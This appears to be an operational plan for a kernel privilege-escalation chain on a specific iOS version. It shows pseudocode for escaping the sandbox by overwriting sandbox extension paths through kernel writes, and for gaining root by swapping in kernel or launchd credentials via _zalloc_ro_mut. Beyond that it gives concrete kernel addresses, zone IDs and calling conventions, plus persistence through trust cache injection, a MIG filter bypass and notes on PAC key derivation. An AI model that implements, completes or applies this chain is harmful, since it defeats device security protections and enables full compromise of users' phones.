# Privilege Escalation Plan — lara-f2 on iOS 27.2.1 / A19 Pro

Complete escalation chain from app sandbox → root + unsandbox.

## Available Primitives (after v4 fix)

| Primitive | Method | MTE-safe? |
|-----------|--------|-----------|
| kread64 | Socket carrier (PTOV socketpair) | Yes |
| kwrite64 | Socket carrier (PTOV socketpair) | Yes (tag-preserving) |
| kcall | Exception port + JOP disable | Yes (no ANE after carrier) |
| Proc walk | allproc list via kread | Yes |

## Phase 1: Sandbox Escape (data-only, no kcall)

### 1a. Resolve our sandbox chain
```
our_proc (from gCtx.proc)
  → proc_ro: kread64(proc + off_proc_p_proc_ro)
    → ucred: kread64(proc_ro + off_proc_ro_p_ucred)
      → normalize with krw_norm_ptr (strip PAC, preserve MTE tag)
      → cr_label: kread64(ucred + 0x78)
        → sandbox: kread64(label + off_label_l_perpolicy_sandbox)
          → ext_set: kread64(sandbox + 0x10)
```

### 1b. Patch extension paths
For each of 16 ext_set buckets:
```
header = kread64(ext_set + bucket*8)
while header && is_kptr(header):
    ext = kread64(header + 0x08)
    data_addr = kread64(ext + 0x40)
    data_len = kread64(ext + 0x48)
    
    if is_kptr(data_addr) && data_len > 0:
        // Overwrite path with "/" (unconstrained)
        kwrite8(data_addr, '/');
        kwrite8(data_addr + 1, 0);
    
    // Also rewrite class to read-write
    class_ptr = kread64(header + 0x10)
    if is_kptr(class_ptr):
        kwritebuf(class_ptr, "com.apple.app-sandbox.read-write\0")
    
    header = kread64(header + 0x00)  // next
```

### 1c. Fill empty slots
Copy the first valid header pointer to all empty ext_set slots.

### 1d. Verify
```
int fd = open("/var/mobile/.sbx_test", O_WRONLY|O_CREAT, 0644);
if (fd >= 0) { close(fd); unlink("/var/mobile/.sbx_test"); }
```

## Phase 2: Root Escalation (requires kcall)

### Option A: _zalloc_ro_mut kcall (PREFERRED)

Requires: kcall, _zalloc_ro_mut VA, ZONE_ID_PROC_RO

**ZONE_ID_PROC_RO = 0x26 (38)** — confirmed from kernelcache disassembly.

```
1. Find kernel_task ucred:
   - Walk allproc to find pid 0 (kernel_task)
   - kread: kernel_proc → proc_ro → ucred (normalize with krw_norm_ptr)

2. Pin thread to target CPU:
   - thread_policy_set(THREAD_AFFINITY_POLICY) — no sandbox check
   - Target CPU must own our proc_ro element's sub-zone partition

3. kcall: _zalloc_ro_mut(
     0x26,              // ZONE_ID_PROC_RO (confirmed)
     our_proc_ro,       // element pointer
     1,                 // operation flags (from disassembly: all callers use w2=1)
     descriptor_ptr,    // 0xfffffe0007eb22b8 + slide (zone-view descriptor)
   )
   
   NOTE: Callers pre-write the new ucred pointer at proc_ro+ucred_offset
   BEFORE calling _zalloc_ro_mut. The function validates and commits.
   So the full sequence is:
   a. kwrite64(our_proc_ro + ucred_offset, kernel_ucred)  ← will MTE-fault?
   b. kcall _zalloc_ro_mut(0x26, our_proc_ro, 1, descriptor)
   
   ALTERNATIVE: If direct kwrite to proc_ro MTE-faults, the kcall itself
   does the STZG (tag-safe store). Need to understand how the function
   receives the new value. May need to pass it on stack or in x4/x5.

4. Verify: getuid() == 0
```

**Internal calling convention** (from disassembly of 3 callers):
- x0 = zone_id (0x26)
- x1 = element pointer (proc_ro address, with correct MTE tag)
- w2 = 1 (atomic/commit flag — all 3 main callers use this value)
- x3 = zone-view descriptor (0xfffffe0007eb22b8 + slide, in __DATA_CONST)
- Callers STR new value at element+offset BEFORE the BL
- _zalloc_ro_mut validates bounds, authenticates zone descriptor (AUTDA),
  then uses STZG to write with correct MTE tags

**Per-CPU affinity**: The zone metadata array is accessible via
name pointer matches "proc_ro".

### Option B: Credential borrow from launchd

Similar to Option A but uses launchd's ucred (pid 1) instead of kernel_task's.
Advantage: launchd ucred has uid 0 + proper entitlements.

### Option C: Stack model race (UNRELIABLE)

Based on Dopamine PR #1101:
1. Worker thread loops setuid(getuid())
2. Race the kauth_cred_alloc stack model
3. Overwrite uid fields before zalloc_ro_mut commits

**Problems**: Offset-dependent, unreliable, rejected by Dopamine maintainer.

## Phase 3: Persistence (requires kcall + root)

### 3a. launchd RemoteCall
Via RemoteCall synthetic worker into launchd:
1. Call sandbox_extension_issue_mach for control/RW ports
2. Consume tokens in exploit process

### 3b. Trust cache (future)
If _load_trust_cache address is resolved:
1. Build trust cache blob with our binary's CDHash
2. kcall to inject into runtime trust cache
3. Binary is now "trusted" by TXM

### 3c. rootvnode access
1. Resolve rootvnode symbol (from profile: gProfileExtra.rootvnode + slide)
2. kread rootvnode → vnode chain
3. Walk namecache to target vnodes
4. Redirect folder vnodes via v_data swap (W0lfSword technique)

## Phase 4: MIG Filter Bypass (iOS 27+)

From DarkSword analysis:
1. Dedicated thread holds sandbox evaluation lock in kernel memory
2. Scan thread stacks for sandbox evaluation function
3. Overwrite return value to allow
4. Release lock

## Implementation Order

1. **v4 IPA test**: Verify pipe count zeroing + ANE release works (no panic)
2. **RemoteCall test**: Verify exception port kcall works on MTE hardware
3. **Sandbox escape**: Implement Phase 1 (data-only, no kcall)
4. **Zone ID resolution**: Build runtime zone_id finder
5. **Root escalation**: Implement Phase 2 Option A (_zalloc_ro_mut kcall)
6. **Persistence**: Implement Phase 3

## Key Addresses (27.2.1 / 24B156)

| Symbol | Candidate VA | Method |
|--------|-------------|--------|
| PAC validator | 0xfffffe000adb3a40 | Confirmed in kernelcache |
| _zalloc_ro_mut | 0xfffffe000ac97da8 | Pattern match (TPIDR+AUTDA+STZG) |
| panic | 0xfffffe000adadf00 | Called from _zalloc_ro_mut |
| Kernel __TEXT_EXEC | 0xfffffe000ab94000 | From segment map |
| _zalloc_ro (alloc) | 0xfffffe000ac98050 | Pattern match (PACIBSP + zone table ref) |
| Zone table base | 0xfffffe000b7aa540 | Referenced by _zalloc_ro prologue |
| Zone metadata | 0xfffffe0007eb22b8 | __DATA_CONST, used by all _zalloc_ro_mut callers |

All addresses are pre-slide. Add KASLR slide (gCtx.slide) for runtime VAs.

## Zone IDs (from kernelcache disassembly)

| Zone ID | Value | Used by |
|---------|-------|---------|
| ZONE_ID_PROC_RO | 0x26 (38) | _zalloc_ro_mut callers (credential/proc_ro update) |
| Alloc zone A | 0x21 (33) | _zalloc_ro callers (new credential allocation) |
| Alloc zone B | 0x24 (36) | _zalloc_ro callers (label/struct allocation) |

Methodology: Disassembled all 8 callers of _zalloc_ro_mut (at kern+0x103da8).
Three main callers (kern+0x61eed4, 0x620bd0, 0x621b3c) load w0=0x26 before BL.
Five singleton callers are tail-call trampolines (BL is first insn — args set by caller).

## PAC Key Derivation (from ios26-kernel-research)

If PAC forgery needed (backup for JOP-disable hardening):
- B-keys derived from rop_pid at thread+0x1C0:
  - APIBKeyLo = rop_pid, APIBKeyHi = rop_pid+1
  - APDBKeyLo = rop_pid+2, APDBKeyHi = rop_pid+3
- A-keys from KernelKey registers with jop_pid at thread+0x1C8
- Apple uses custom PAC cipher (not QARMA) — extracted keys may not forge directly
